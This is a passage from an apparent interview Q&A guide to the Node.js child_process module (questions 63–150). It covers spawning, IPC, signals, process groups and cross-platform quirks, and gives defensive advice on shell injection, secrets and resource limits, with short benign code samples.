`child.killed` is `true` when `child.kill()` successfully sent a signal to the process. It does not tell you that the process has stopped. `exitCode` is the exit status that the process reported after it ended. Use `exitCode` or the `'exit'` event to know that the process has finished.

## 63: How do you run a .cmd or .bat file on Windows?

Since Node.js 18.20.2, 20.12.2 and 21.7.3, spawning `.bat` or `.cmd` files without a shell throws an `EINVAL` error. Pass `shell: true` for those files, or run `cmd.exe` directly with `['/d', '/s', '/c', ...]` arguments. Be careful with user input in those cases, because the shell is in use.

## 64: When would you use stdio inherit instead of pipes while debugging?

`'inherit'` shows the child's output in your terminal immediately, so you can see progress and prompts. Pipes are better in production code, because you can log, filter or parse the output. A common approach is to inherit during development and switch to pipes once you need the data.

## 65: How do you choose a different shell with the shell option?

Pass a string that names the shell program. For example, `{ shell: '/bin/bash' }` runs the command in Bash rather than `/bin/sh`, which lets you use Bash-only syntax such as arrays. Only do this when you need the shell features, because the injection risks still apply.

## 66: Which fields do you read from an exec error?

Read `error.code` for the exit code, `error.signal` for the signal that stopped the process, and `error.killed` for a timeout or abort. The `stderr` string that the callback received is the best source for what the program said. Log all of these when a command fails in a job.

## 67: How do you run a Node.js script with more memory than the default?

Pass a V8 flag in `execArgv` when you fork the script, for example `fork('./job.js', [], { execArgv: ['--max-old-space-size=4096'] })`. This applies only to that child. Give the flag to the parent instead if you want all of its children to use it.

## 68: How do you test code that starts child processes?

You can run the real program in an integration test and check its exit code and output. For unit tests, pass the spawn function in as a dependency, or use a mock with `node:test`, so the test does not start real programs. Keep the real spawn call in a small function that is easy to replace.

## 69: How do you run several commands one after another with async and await?

Loop over the commands with `for...of` and `await` each one inside the loop. Use a `try/catch` around each step if you want to continue after a failure. This keeps the code easy to read and makes the order clear.

```js
import { execFile } from "node:child_process";
import { promisify } from "node:util";

const run = promisify(execFile);

for (const [cmd, args] of [
  ["npm", ["ci"]],
  ["npm", ["run", "build"]],
]) {
  await run(cmd, args);
}
```

## 70: How do you run many commands in parallel but limit how many run at once?

Write a small queue, or run them in batches with `Promise.all`. Do not start hundreds of processes at the same time, because each one uses memory, file descriptors and CPU. A limit of the number of CPU cores is a common starting point.

## 71: What does the detached option do?

On Unix-like systems, `detached: true` starts the child as the leader of a new process group and session. This lets you send a signal to the whole group, and it lets the child keep running after the parent exits if you also call `unref()`. On Windows, it gives the child its own console window.

## 72: How do you let the parent exit without waiting for a detached child?

Call `child.unref()` after you start it. Node.js normally waits for the child before it exits, and `unref` removes that wait. Also set `stdio` to `'ignore'` or to files, so the parent does not keep pipes open.

```js
import { spawn } from "node:child_process";
import { openSync } from "node:fs";

const out = openSync("/var/log/worker.log", "a");
const child = spawn("node", ["worker.js"], {
  detached: true,
  stdio: ["ignore", out, out],
});
child.unref();
```

## 73: How do you kill a process and all of its children?

On Unix-like systems, start the child with `detached: true`, then send the signal to the negative PID, which targets the whole process group: `process.kill(-child.pid, 'SIGTERM')`. On Windows, run `taskkill /pid <pid> /T /F` through `execFile`, because `/T` stops the child tree.

## 74: Why do grandchildren sometimes survive after you kill the child?

Killing a process does not automatically stop the processes it started. Each grandchild has its own PID, so the signal reaches only the process you named. Starting the child as a process group leader, and signalling the group, is the usual fix on Unix-like systems.

## 75: When is it fine to use the sync variants?

The sync variants are fine in command-line scripts, build tools and start-up code, where waiting is acceptable and simple code helps. Do not use them inside request handlers or loops that serve many users, because each call blocks every other task on the event loop.

## 76: What does the serialization option do in fork?

It chooses how IPC messages are encoded. `'json'` is the default and uses `JSON.stringify`, so only JSON-safe values work. `'advanced'` uses the structured clone algorithm through `v8.serialize`, so values such as `Map`, `Set`, `Date` and typed arrays can be sent.

## 77: What types can you send over IPC with json and advanced serialization?

With `'json'`, you can send strings, numbers, booleans, `null`, arrays and plain objects. `undefined` and functions are lost, and a `Date` becomes a string. With `'advanced'`, most built-in types survive, but functions, class instances and symbols still do not.

## 78: Can you send a server or socket to a child process?

Yes. Pass the handle as the second argument of `send`, for example `child.send('server', server)`. The child receives it in the `'message'` event as the second argument, and it can use it as if it created the server itself. This is how Node.js cluster shares a listening port across workers.

## 79: How do you restart a child process when it crashes?

Listen for `'exit'` in the parent and start a new child when the exit was not expected. Keep a counter so you do not restart forever, and add a delay between restarts. A small supervisor like this is often enough for a background worker.

```js
import { fork } from "node:child_process";

let stopping = false;

function start() {
  const child = fork("./worker.js");
  child.on("exit", () => {
    if (!stopping) setTimeout(start, 1000);
  });
  return child;
}
start();
// On shutdown, set stopping = true before you stop the child.
```

## 80: How do you make the parent stop its children when it exits?

Add a `process.on('exit')` handler that calls `child.kill()`. Only synchronous code runs in that handler, and `kill` is synchronous, so this works. It does not run when the parent is killed with `SIGKILL` or crashes hard, so combine it with the IPC disconnect check in the child.

## 81: What happens to child processes when you press Ctrl+C in a terminal?

The terminal sends `SIGINT` to the foreground process group. That group usually includes the parent and any children that did not start a new group. If you use `detached: true`, the child is in a different group and does not receive the terminal signal, so you must forward it yourself.

## 82: How do you forward a signal from the parent to the child?

Listen for the signal in the parent and call `child.kill` with the same name. For example, `process.on('SIGTERM', () => child.kill('SIGTERM'))`. This lets the child clean up before it exits, which is the normal behavior for container shutdowns.

## 83: Why can a child process not catch SIGKILL?

`SIGKILL` is handled by the operating system kernel, which stops the process without giving it a chance to run code. Because of that, the child cannot clean up, flush files or close connections. Use it only after `SIGTERM` has failed for a reasonable time.

## 84: How do you check whether a command exists before you run it?

The simplest method is to run the command and handle the `ENOENT` error that spawn emits when the program is missing. Checking with `which` or `where` is also possible, but it is another process to start and it behaves differently on each platform.

## 85: How do you parse JSON output from a command?

Read the output as a string, trim it, and pass it to `JSON.parse`. Wrap the parse in `try/catch`, because a warning or a debug line printed to stdout will break the parse. Many tools have a flag that prints JSON only, such as `--json`.

## 86: How do you split output lines that come from Windows tools?

Windows tools often end lines with `\r\n`. Split on `/\r?\n/` so you do not keep a stray `\r` at the end of each line. Trim the result if you only want the visible text.

## 87: How do you run a command as a different user?

Pass the numeric `uid` and `gid` options, which are supported on Unix-like systems. The parent usually needs to run as root for this to work. Only do this with care, because the child then has that user's permissions, and you should validate every argument.

## 88: How do you handle failures when using exec with promises?

Wrap the promisified call in `try/catch`. The rejected error has `code`, `signal`, `stdout` and `stderr` properties, so you can log what the command said before it failed. Do not hide the error by returning an empty string.

## 89: Is execFile still limited by memory the way exec is?

Yes. `execFile` buffers the output in memory up to `maxBuffer`, just like `exec`. The difference is the shell. Both are fine for small output, but for large output, use `spawn` and read the stream.

## 90: How do you avoid blocking the event loop when running commands?

Use the async functions: `spawn`, `exec`, `execFile` or `fork`. Their work happens in the background, and your code continues while the child runs. Only the sync variants block, so replace them in server code.

## 91: How do you write an integration test that checks a CLI with spawn?

Run the CLI with `spawn` or `execFile` in the test, collect stdout and stderr, and check the exit code. Use a small fixture folder and pass `cwd` so the test does not depend on the machine it runs on. This is a good way to test argument parsing and error messages.

## 92: How do you pass arguments that contain spaces?

Put each argument in its own array item, such as `['--name', 'My Project']`. You do not add quotes, because Node.js passes the strings directly to the program. Adding quotes yourself makes the program receive the quote characters too.

## 93: What does windowsVerbatimArguments do?

On Windows, Node.js normally quotes each argument before it builds the command line. Setting `windowsVerbatimArguments: true` turns that off, so the arguments are passed exactly as you wrote them. Use it only when a tool does its own quoting, and it is set automatically when `shell` points to `cmd.exe`.

## 94: Are stdout and stderr output ordered when you read them separately?

No. They are separate pipes, so their chunks can arrive in any order relative to each other. If the order matters, use `stdio: 'inherit'` on a terminal, or redirect stderr to stdout inside the command with `2>&1` when you use a shell.

## 95: How do you start a long-running server as a child and wait until it is ready?

Start it with `spawn`, then read `stdout` for a line the server prints when it is ready, such as "listening on port 3000". Another option is to poll the port with a small loop that tries to connect. Add a timeout, so the parent does not wait forever if the server fails to start.

## 96: How do you restart a crashed child with exponential backoff?

Double the delay after each failed start, up to a maximum, and reset the delay when the child stays up for a while. This stops a broken program from using all of the CPU, and it still recovers quickly from a one-time crash.

## 97: How do you make sure you have all the output before you read the result?

Wait for the `'close'` event, not `'exit'`. `'exit'` can fire while data is still in the stdout or stderr pipes. The `close` event fires after those streams have ended, so the output is complete at that point.

## 98: What is the difference between the data and end events on child.stdout?

`'data'` fires each time a chunk of output arrives, and it can happen many times. `'end'` fires once, after the last chunk, when the program has closed its output. Collect chunks on `'data'` and use the result on `'end'`, or on `'close'` of the child.

## 99: How do you run a child with a specific working directory and environment for a job?

Set `cwd` and `env` in the options object, and keep the environment small. Include only the variables the job needs, such as `PATH`, `HOME` and the job's own settings. This prevents secrets from the parent process leaking into the child.

## 100: When should you pick child processes over worker threads?

Pick child processes when you need to run a different program, a shell command, or code that must be isolated, such as a crash-prone parser. Pick worker threads when you run JavaScript in the same app and need to share memory or avoid process start-up cost. For CPU work in plain JavaScript, worker threads are usually cheaper.

# Advanced Questions (101-150)

## 101: How does Node.js create a child process under the hood?

Node.js uses libuv, which starts the new program with an operating system call. On Unix-like systems, that means creating a new process and then replacing its image with the requested program, and libuv chooses the fastest call available on the platform. Node.js does not expose which call it used, so application code should not depend on the details.

## 102: What role does libuv play in child process handling?

libuv owns the process handle, the pipes for stdio and the IPC channel. It watches for child exits and tells the event loop when to emit `'exit'` and `'close'`. Node.js JavaScript sees only the events, while libuv deals with the operating system work.

## 103: How does Node.js avoid leaving zombie processes?

A process that has exited but has not been collected by its parent stays in the process table as a zombie. On Unix-like systems, libuv installs a handler for `SIGCHLD` and collects the exit status of each child that ends. As long as your program keeps running, zombies from children that Node.js started are cleaned up automatically.

## 104: How are stdio pipes implemented?

Each pipe is a pair of file descriptors. The parent keeps one end, and the child gets the other end as its stdin, stdout or stderr, which the operating system copies into place when the process starts. Data written by the child waits in a kernel buffer until the parent reads it, which is why an unread pipe can block the child.

## 105: How expensive is starting a child process compared with a thread?

A process has its own address space, its own file descriptor table and its own copy of the runtime, so it costs more memory and more time to start than a thread. Starting a Node.js child can take tens of milliseconds and tens of megabytes. That is why a pool of long-lived children is usually better than starting one for every small job.

## 106: How does the IPC channel carry messages?

The channel is a pipe or a Unix domain socket that the parent and child share. With `'json'` serialization, each message is turned into a JSON string and sent with a newline as the delimiter, then parsed on the other side. This means a message must never contain a raw newline inside its serialized form, which `JSON.stringify` already ensures.

## 107: What are the limits of advanced serialization?

`'advanced'` uses the structured clone algorithm that `v8.serialize` implements. It supports more built-in types than JSON, but it still cannot send functions, symbols, class instances with methods, or objects that hold native handles, except through the `sendHandle` argument. Large messages are also copied in full, so send references or IDs for big data.

## 108: How do process groups and sessions affect signals?

Every process belongs to a process group, and a terminal signal such as `SIGINT` goes to the whole foreground group. A process started with `detached: true` calls `setsid` on Unix-like systems, so it starts a new session and group. This is useful for background jobs, but it also means the terminal will not stop them for you.

## 109: What causes EPIPE errors on child stdin?

An `EPIPE` error appears when you write to a pipe whose reader has closed, for example after the child exits before it reads all of its input. Node.js reports it as an `'error'` event on `child.stdin`. Attach a listener to `child.stdin` so the error does not crash the parent, and check the exit code to decide what happened.

```js
child.stdin.on("error", (err) => {
  if (err.code !== "EPIPE") throw err;
});
```

## 110: How would you design a job runner around child processes?

Keep a queue with a concurrency limit, give each job a timeout and a `killSignal`, and wire an `AbortSignal` to shutdown. Record the job ID, exit code and the last part of stderr, and make jobs idempotent so retries are safe. Run each job in its own working folder so jobs do not overwrite each other.

## 111: How do you guard against orphaned grandchildren?

Start the child with `detached: true` on Unix-like systems so it leads its own process group, then signal the group with a negative PID. If the child itself starts other programs, make sure the grandchildren are in the same group, which they are by default. A container or a cgroup gives a stronger guarantee, because it can stop everything in the box at once.

## 112: Why is the shell a security boundary?

The shell turns one string into a series of commands, so any character that the shell treats specially becomes a way to run more code. That makes every string that reaches a shell part of the program's trust surface. Using `execFile` or `spawn` with arrays removes the shell from the path, which shrinks that surface to the arguments only.

## 113: How do you restrict child processes in a Node.js app?

Use the permission model. Running with `--permission` and without `--allow-child-process` stops the program from creating children. You can also drop privileges with a separate user, use a container, set a seccomp profile, and scrub the environment passed to the child. Each layer covers a different risk, so combine them when the input is untrusted.

## 114: How are file descriptors handled between parent and child?

Only the descriptors listed in `stdio` are passed to the child, and Node.js marks its other descriptors as close-on-exec. That keeps sockets and files from leaking into a program you did not intend to run. If you pass a file descriptor number in `stdio`, the child gets that descriptor at the same position.

## 115: How does Node.js enforce maxBuffer?

Each time output arrives, Node.js adds the bytes to a running total. When the total passes `maxBuffer`, it stops the child with the kill signal and gives the callback an error whose code is `ERR_CHILD_PROCESS_STDIO_MAXBUFFER`. The output collected so far is returned in the error. This protects the parent from memory exhaustion, but it does not limit a stream you read yourself.

## 116: How do you handle UTF-8 characters that are split across chunks?

A multibyte character can span two chunks, so decoding each chunk alone can produce replacement characters. Call `setEncoding('utf8')` on the stream, which uses a string decoder that holds the partial bytes. Otherwise, decode the whole buffer once at the end.

## 117: What is the exact order of exit, stdio end and close events?

The `'exit'` event fires when the process ends. Each stdio stream then emits `'end'` and `'close'` as its pipe drains and closes, and the child object emits `'close'` after all of those are done. Data events can still arrive after `'exit'`, which is why result handling belongs in `'close'`.

## 118: How do you shut down many children gracefully when a server stops?

Stop accepting new jobs first, send `SIGTERM` to each running child, and wait for `'exit'` with a deadline. Children that do not exit before the deadline get `SIGKILL`. Run this in the parent's shutdown handler and keep the whole sequence under the time your orchestrator allows, such as the grace period in Kubernetes.

## 119: A CI job sometimes hangs during a command. What do you check?

Check whether the child is waiting for input on stdin, for example a yes/no prompt. Set `stdio[0]` to `'ignore'` or call `child.stdin.end()` right after the spawn so the program sees end of input. Also set a `timeout` so the job fails fast instead of running until the CI system kills it.

## 120: A child prompts for a password and the parent never returns. How do you fix it?

Programs that read passwords from the terminal may open `/dev/tty` directly, which bypasses the pipes. Pass the credential through a supported option, an environment variable set only for that child, or a credential helper. Avoid putting secrets in command-line arguments, because other users can read them with `ps`.

## 121: A command works on your laptop but fails in production with ENOENT. Why?

The production `PATH` is probably different, or the program is not installed in the container image. Node.js searches the `PATH` of the environment you pass to the child, so check `env.PATH` in the service. Use an absolute path for critical binaries, and install them in the image as part of the build.

## 122: Memory keeps growing when a service runs many exec calls. What is wrong?

Each `exec` call keeps all of its output in memory until the callback runs, so many large results at the same time add up. Also, a process that is never reaped can keep its buffers alive in the parent. Switch to `spawn` for large output, cap concurrency, and check that every child reaches `'close'`.

## 123: How would you migrate code that uses execSync in a web server?

Replace each call with `exec`, `execFile` or `spawn`, and make the calling function `async`. Return a promise from a helper that wraps the child, and handle the error and timeout in the same place. Add a test that checks the server keeps answering requests while a command runs.

## 124: How do you measure the cost of child processes in a service?

Record the time from spawn to `'spawn'`, then from `'spawn'` to `'close'`, and log the exit code and the output size. Use operating system tools such as `ps` on the child's `pid` to watch its memory and CPU, since `process.resourceUsage()` only reports on the current process. Compare the cost with running the same work in a worker thread, so you can choose on numbers.

## 125: What differs between Windows and Unix-like systems for child processes?

Windows has no `SIGTERM` for graceful stops in the same sense, and a signal name is mapped to a forced termination. Windows does not have process groups in the same way, so `process.kill(-pid)` does not work, and you must use `taskkill /T`. Paths, quoting and the default shell also differ, so test process code on each platform you ship.

## 126: How does the cluster module use child processes?

Cluster workers are created with the same mechanism as `fork`, so each worker is a Node.js process with an IPC channel. The primary process then shares the listening socket with the workers, and on most platforms it distributes incoming connections in round-robin order. Cluster adds policy on top of fork, such as restarting workers and sharing ports.

## 127: How do you share a listening socket with a forked child?

Create the server in the parent, then send it to the child with `child.send('server', server)`. The child receives a handle through the `'message'` event and can call `listen` on it or use it directly. Only one side should accept connections at a time, or the ordering of requests will be hard to reason about.

## 128: When would you choose worker threads over child processes?

Choose worker threads when the work is JavaScript, when you want to share memory through `SharedArrayBuffer` or transfer `ArrayBuffer`s, and when start-up cost matters. Choose child processes when you need isolation from crashes, a different language or program, or separate permissions. Child processes are the safer boundary, while worker threads are the cheaper one.

## 129: How do you design an IPC protocol between a parent and a child?

Give every message a `type` field and an `id` for requests, and version the protocol in the first message. Keep payloads small and document each type in one place. Treat every message from the other side as untrusted input, and validate it before you use it.

## 130: How do you build request and response over IPC?

Keep a `Map` from request ID to a pending promise with a timeout. When a message with that ID comes back, resolve or reject the matching promise and remove it from the map. Without the timeout, a lost or crashed child leaves promises pending forever.

```js
const pending = new Map();
let nextId = 1;

function call(child, type, payload, ms = 5000) {
  const id = nextId++;
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      pending.delete(id);
      reject(new Error(`timeout: ${type}`));
    }, ms);
    pending.set(id, { resolve, reject, timer });
    child.send({ id, type, payload });
  });
}

child.on("message", (msg) => {
  const entry = pending.get(msg.id);
  if (!entry) return;
  clearTimeout(entry.timer);
  pending.delete(msg.id);
  entry.resolve(msg.payload);
});
```

## 131: How do you handle backpressure over IPC?

`child.send` returns a boolean, and it accepts a callback that runs when the message has been written. The return value is only a hint, so a fast producer can still build a queue in memory. For strong control, make the child send an acknowledgment and allow only a fixed number of messages in flight.

## 132: What happens if the child blocks its event loop while the parent sends messages?

The messages wait in the pipe, and the child handles them only after its current synchronous work ends. The parent does not know the child is stuck unless it has a timeout or a heartbeat. Add a heartbeat message on an interval and restart the child when the heartbeats stop.

## 133: How do you reduce the risk of exec when PATH or other environment variables are untrusted?

Set `env` explicitly, with a fixed `PATH` that holds only trusted directories, and call programs by absolute path where possible. An attacker who controls `PATH` can place a fake binary in front of the real one. Also clear variables such as `NODE_OPTIONS` and `LD_PRELOAD` when the child runs untrusted code.

## 134: How do you stop a fork bomb or runaway spawning in a service?

Put a hard cap on concurrent children, and count the spawns per minute for each user or route. Use operating system limits such as `ulimit -u` or a cgroup pids limit so the whole container stops at a fixed number of processes. A cap in the application alone can be bypassed by a bug in one code path.

## 135: How do you isolate children with containers or cgroups?

Run each job in a container or a cgroup with a memory limit, a CPU quota, a pids limit and no network if the job does not need it. The Node.js child then has the limits enforced by the kernel, not by the code. This also gives you one switch to stop the whole job.

## 136: How do you pass tracing context to a child process?

Pass the trace ID in an environment variable such as `TRACE_ID`, or in the first IPC message. The child then adds it to its logs and spans, so a request can be followed across both processes. Keep the names of these variables in one shared module, so parent and child agree on them.

## 137: How do you capture the reason a child crashed?

Keep the last part of stderr in a ring buffer, and log it with the exit code and signal when the child ends. Node.js diagnostic reports can help with a crash in a JavaScript process that writes its own report. The parent should record enough to reproduce the failure, such as the arguments with secrets removed.

## 138: How do you test child process code without starting real programs?

Pass a `spawn`-compatible function into your module, and in tests give it a fake that returns an `EventEmitter` with fake stdio streams. Emit the events that you want to test, such as a crash or an error. This keeps the test fast and makes timing deterministic.

## 139: Scenario: a web API must convert uploaded images with a command-line tool. How do you design it?

Write the upload to a temporary folder with a random name, never with the user's file name. Run the converter with `execFile` and a fixed argument list, with a timeout, a memory limit and a concurrency cap. Validate the file type first, return a job ID, and delete the temporary files when the job ends.

## 140: Scenario: a detached worker keeps running after the web server restarts. What do you do?

Give each worker a unique ID and write its PID to a file or a database when it starts. On startup, the server reads that record, checks whether the PID still belongs to the expected program, and either reattaches or stops it. Without this record, the server cannot find or clean up its old workers.

## 141: How can a child exit when its parent dies unexpectedly?

Have the child listen for the `'disconnect'` event on `process`. When the parent dies, the IPC channel closes, and the child can clean up and call `process.exit()`. This works only for children started with an IPC channel, such as `fork`.

```js
// worker.js
process.on("disconnect", () => {
  process.exit(0);
});
```

## 142: How do you stop a child on Windows, where SIGTERM does not behave like it does on Linux?

Ask the child to shut down through its IPC channel or a local socket, then fall back to `taskkill /pid <pid> /T /F` if it does not exit in time. Design the child so it has a graceful path that does not depend on the signal name. Test shutdown on Windows as a separate step.

## 143: How do file descriptor limits affect many children?

Each child uses several descriptors in the parent for its pipes, and the limit is set per process. When you run many children, you can see `EMFILE` or `EAGAIN` errors during spawn. Keep the concurrency low, close streams when they end, and raise the limit only after you have fixed the leak.

## 144: What does a large environment cost?

Each spawn copies the environment into the new process, so a large `env` adds work and memory use. It can also exceed the operating system limit for the size of the argument and environment block, which makes the spawn fail. Pass only what the child needs, and put large settings in a file.

## 145: How do you keep secrets out of child process arguments and environments?

Arguments are visible to other users through `ps` on many systems, so do not put passwords or tokens there. Pass secrets through stdin, a file with tight permissions, or an environment variable that is set only for that child. Also avoid logging the full command line, because that leaks the same values.

## 146: How do you retry a spawn that failed with a temporary error?

Retry only errors that are safe to retry, such as `EAGAIN`, and only if the job is idempotent. Use exponential backoff with jitter and a retry limit. Do not retry a command that already changed data, because the second run can do the change twice.

## 147: How do you choose between buffering output and streaming it?

Buffer when the output is small, the callback code is simple, and you need the whole result before you act. Stream when the output may be large, when you want progress, or when you can process it line by line. Streams use constant memory, but they need careful error and backpressure handling.

## 148: What is the risk of forwarding user input into a sub-command?

The sub-command may accept more options than you expect, and some options run code, write files or fetch remote content. Build the argument list from an allowlist of options and values, and never forward a raw string from the request. Check the tool's documentation for dangerous flags.

## 149: What are the production best practices for child_process?

Use `execFile` or `spawn` with array arguments, set `cwd` and `env` explicitly, and add timeouts with an `AbortSignal` for cancellation. Limit concurrency, read every stream, handle `'error'` on the child and its stdio, and collect the exit code. Log the command name and job ID, but not secrets, and test shutdown and failure paths.

## 150: How would you review a pull request that adds child process code?

Look for `exec` or `shell: true` with any non-constant string, and check where each argument comes from. Confirm there is a timeout, a concurrency limit, stdout and stderr are handled, `'error'` has a listener, and the child environment is limited. Finally, check the tests cover a missing binary, a non-zero exit and a timeout.
